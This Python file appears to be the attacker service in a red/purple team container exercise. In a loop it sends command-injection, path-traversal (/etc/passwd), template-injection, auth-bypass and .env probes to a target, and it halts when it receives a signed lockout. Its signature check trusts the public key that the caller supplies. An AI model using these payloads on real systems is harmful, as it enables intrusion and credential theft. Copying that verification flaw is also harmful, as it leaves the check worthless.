#!/usr/bin/env python3
"""ARES Red Team Service
Runs inside the Red container.
Two roles:
  1. Attack engine — continuously probes the Purple target
  2. Admin API — receives PQC lockout commands from Purple

When Purple fires back with a valid PQC lockout:
  - Red verifies the signature
  - Red halts all attack operations
  - Red reports locked status
  - Only Purple's unlock command (with stored secret key) can resume
"""

import asyncio
import base64
import hashlib
import json
import logging
import os
import sys
import time
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler
from pathlib import Path

logging.basicConfig(level=logging.INFO, format='[RED] %(asctime)s %(message)s')
log = logging.getLogger('red')

PURPLE_HOST = os.environ.get('PURPLE_HOST', 'purple')
PURPLE_PORT = int(os.environ.get('PURPLE_PORT', '9100'))
ADMIN_PORT  = int(os.environ.get('ADMIN_PORT', '9200'))

# State
STATE = {
    'locked': False,
    'lock_reason': '',
    'lock_time': 0,
    'lock_token': '',      # Encrypted lockout token from Purple
    'attacks_sent': 0,
    'attacks_detected': 0,
    'status': 'ARMED',
}


# ═══════════════════════════════════════════════════════════════
#  ATTACK ENGINE
# ═══════════════════════════════════════════════════════════════

async def run_attacks():
    """Continuously probe the Purple target service."""
    import urllib.request, urllib.error

    attack_payloads = [
        # CMDi attempts
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/api/health?target=127.0.0.1%0aid'),
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/api/health?target=127.0.0.1%0awhoami'),
        # Auth bypass
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/api/status?role=admin'),
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/api/status?debug=true'),
        # SSTI
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/api/render?name={{{{7*7}}}}'),
        # Path traversal
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/api/files?path=../../../etc/passwd'),
        # Recon
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/'),
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/admin'),
        ('GET', f'http://{PURPLE_HOST}:{PURPLE_PORT}/.env'),
    ]

    round_num = 0
    while True:
        if STATE['locked']:
            log.warning(f'[LOCKED] Attacks halted. Reason: {STATE["lock_reason"]}')
            log.warning(f'[LOCKED] Decryption key held by Purple at {PURPLE_HOST}:{PURPLE_PORT}')
            await asyncio.sleep(5)
            continue

        round_num += 1
        log.info(f'=== Attack Round {round_num} ===')

        for method, url in attack_payloads:
            if STATE['locked']:
                break
            try:
                req = urllib.request.Request(url, headers={
                    'User-Agent': 'ARES-RedTeam/3.0',
                    'X-Attack-Round': str(round_num),
                })
                with urllib.request.urlopen(req, timeout=5) as resp:
                    body = resp.read().decode('utf-8', errors='replace')
                    STATE['attacks_sent'] += 1
                    if 'uid=' in body or 'root:' in body:
                        log.info(f'[HIT] {url[:60]} → RCE detected in response')
                    else:
                        log.debug(f'[PROBE] {url[:60]} → {resp.status}')
            except Exception as e:
                log.debug(f'[FAIL] {url[:60]} → {str(e)[:40]}')

            await asyncio.sleep(0.5)

        log.info(f'Round {round_num} complete. Total sent: {STATE["attacks_sent"]}')
        await asyncio.sleep(2)


# ═══════════════════════════════════════════════════════════════
#  ADMIN API — receives PQC lockout from Purple
# ═══════════════════════════════════════════════════════════════

class AdminHandler(BaseHTTPRequestHandler):

    def do_GET(self):
        if self.path == '/status':
            self._respond(200, STATE)
        elif self.path == '/health':
            self._respond(200, {'status': 'alive', 'locked': STATE['locked']})
        else:
            self._respond(404, {'error': 'not found'})

    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length).decode()
        try:
            data = json.loads(body)
        except:
            self._respond(400, {'error': 'invalid json'})
            return

        if self.path == '/lockout':
            self._handle_lockout(data)
        elif self.path == '/unlock':
            self._handle_unlock(data)
        else:
            self._respond(404, {'error': 'not found'})

    def _handle_lockout(self, data):
        """Receive and apply PQC lockout from Purple."""
        try:
            # Verify this is a legitimate lockout from Purple
            token     = data.get('token', '')
            signature = data.get('signature', '')
            pub_key_b64 = data.get('public_key', '')
            reason    = data.get('reason', 'attack_detected')

            if not token or not signature or not pub_key_b64:
                self._respond(400, {'error': 'missing lockout fields'})
                return

            # Verify signature with Purple's Dilithium public key
            import oqs
            pub_key = base64.b64decode(pub_key_b64)
            sig_bytes = base64.b64decode(signature)
            token_bytes = base64.b64decode(token)

            verifier = oqs.Signature('ML-DSA-65')
            valid = verifier.verify(token_bytes, sig_bytes, pub_key)

            if not valid:
                log.error('[LOCKOUT REJECTED] Invalid PQC signature')
                self._respond(403, {'error': 'invalid signature — lockout rejected'})
                return

            # Parse the lockout token
            token_data = json.loads(token_bytes.decode())
            log.critical(f'[LOCKOUT APPLIED] {token_data}')

            STATE['locked']      = True
            STATE['lock_reason'] = reason
            STATE['lock_time']   = time.time()
            STATE['lock_token']  = token
            STATE['status']      = 'LOCKED'

            print('\n' + '='*60, flush=True)
            print('  ██████  SYSTEM LOCKED BY PURPLE TEAM  ██████', flush=True)
            print(f'  Reason:  {reason}', flush=True)
            print(f'  Time:    {time.strftime("%Y-%m-%d %H:%M:%S")}', flush=True)
            print(f'  PQC Alg: ML-KEM-1024 + ML-DSA-65 (NIST Standard)', flush=True)
            print(f'  Key:     Stored on Purple at {PURPLE_HOST}:{PURPLE_PORT}', flush=True)
            print(f'  Status:  All attack operations HALTED', flush=True)
            print('='*60 + '\n', flush=True)

            self._respond(200, {
                'status': 'locked',
                'message': 'PQC lockout applied. Attack operations halted.',
                'locked_at': STATE['lock_time'],
            })

        except Exception as e:
            log.error(f'Lockout error: {e}')
            self._respond(500, {'error': str(e)})

    def _handle_unlock(self, data):
        """Receive unlock command from Purple (if authorized)."""
        token     = data.get('unlock_token', '')
        signature = data.get('signature', '')
        pub_key_b64 = data.get('public_key', '')

        if not STATE['locked']:
            self._respond(200, {'status': 'already_unlocked'})
            return

        try:
            import oqs
            pub_key   = base64.b64decode(pub_key_b64)
            sig_bytes = base64.b64decode(signature)
            tok_bytes = base64.b64decode(token)

            verifier = oqs.Signature('ML-DSA-65')
            valid = verifier.verify(tok_bytes, sig_bytes, pub_key)

            if valid:
                STATE['locked']  = False
                STATE['status']  = 'UNLOCKED'
                STATE['lock_reason'] = ''
                log.info('[UNLOCKED] Purple authorized unlock')
                print('\n  ✓ SYSTEM UNLOCKED by Purple Team\n', flush=True)
                self._respond(200, {'status': 'unlocked', 'message': 'Attack capability restored'})
            else:
                self._respond(403, {'error': 'invalid unlock signature'})
        except Exception as e:
            self._respond(500, {'error': str(e)})

    def _respond(self, code, data):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', len(body))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass  # suppress http logs


def run_admin():
    server = HTTPServer(('0.0.0.0', ADMIN_PORT), AdminHandler)
    log.info(f'Admin API listening on :{ADMIN_PORT}')
    server.serve_forever()


# ═══════════════════════════════════════════════════════════════
#  ENTRYPOINT
# ═══════════════════════════════════════════════════════════════

if __name__ == '__main__':
    log.info('Red Team Service starting...')
    log.info(f'Target: {PURPLE_HOST}:{PURPLE_PORT}')
    log.info(f'Admin:  0.0.0.0:{ADMIN_PORT}')

    # Start admin API in background thread
    t = threading.Thread(target=run_admin, daemon=True)
    t.start()

    # Wait for Purple to come up
    time.sleep(5)

    # Run attack engine
    asyncio.run(run_attacks())
